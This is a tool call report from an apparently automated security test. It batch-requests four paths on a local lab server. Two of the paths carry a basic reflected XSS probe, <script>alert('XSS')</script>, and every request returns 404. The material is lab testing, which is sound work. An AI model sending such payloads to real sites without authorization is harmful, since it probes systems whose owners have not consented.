# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2-1
- **Call ID**: 3ETH47FqCAkJvYOC72hUJlvnovK

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32825
concurrent: 4
delay-seconds: 0
https: auto
keyword: XSS
max-body-size: 8192
method: GET
paths: |-
    /page/static/css/xss/
    /page/static/css/xss/xss11.css
    /page/static/css/xss/?xss=<script>alert('XSS')</script>
    /page/static/css/xss/xss11.css?xss=<script>alert('XSS')</script>
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 4
[info] Concurrency: 4, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/4] /page/static/css/xss/ -> Status: 404, Size: 232 bytes
[info] [4/4] /page/static/css/xss/xss11.css?xss=<script>alert('XSS')</script> -> Status: 404, Size: 232 bytes
[info] [3/4] /page/static/css/xss/?xss=<script>alert('XSS')</script> -> Status: 404, Size: 232 bytes
[info] [2/4] /page/static/css/xss/xss11.css -> Status: 404, Size: 232 bytes
[info] === Batch Request Summary ===
[info] Total: 4, Success: 4, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2245751240.txt
[info] === Batch HTTP Request Results ===
Total Requests: 4
Successful: 4
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /page/static/css/xss/
Status: 404
Size: 232 bytes
HTTPS: false
Response:
HTTP/1.0 404 NOT FOUND
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:44:04 GMT
Content-Length: 232

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #4 ---
Path: /page/static/css/xss/xss11.css?xss=<script>alert('XSS')</script>
Status: 404
Size: 232 bytes
HTTPS: false
Response:
HTTP/1.0 404 NOT FOUND
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:44:04 GMT
Content-Length: 232

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #3 ---
Path: /page/static/css/xss/?xss=<script>alert('XSS')</script>
Status: 404
Size: 232 bytes
HTTPS: false
Response:
HTTP/1.0 404 NOT FOUND
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:44:04 GMT
Content-Length: 232

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #2 ---
Path: /page/static/css/xss/xss11.css
Status: 404
Size: 232 bytes
HTTPS: false
Response:
HTTP/1.0 404 NOT FOUND
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:44:04 GMT
Content-Length: 232

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /page/static/css/xss/                              404      232       
[info] 4      /page/static/css/xss/xss11.css?xss=<script>al...   404      232       
[info] 3      /page/static/css/xss/?xss=<script>alert('XSS'...   404      232       
[info] 2      /page/static/css/xss/xss11.css                     404      232       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
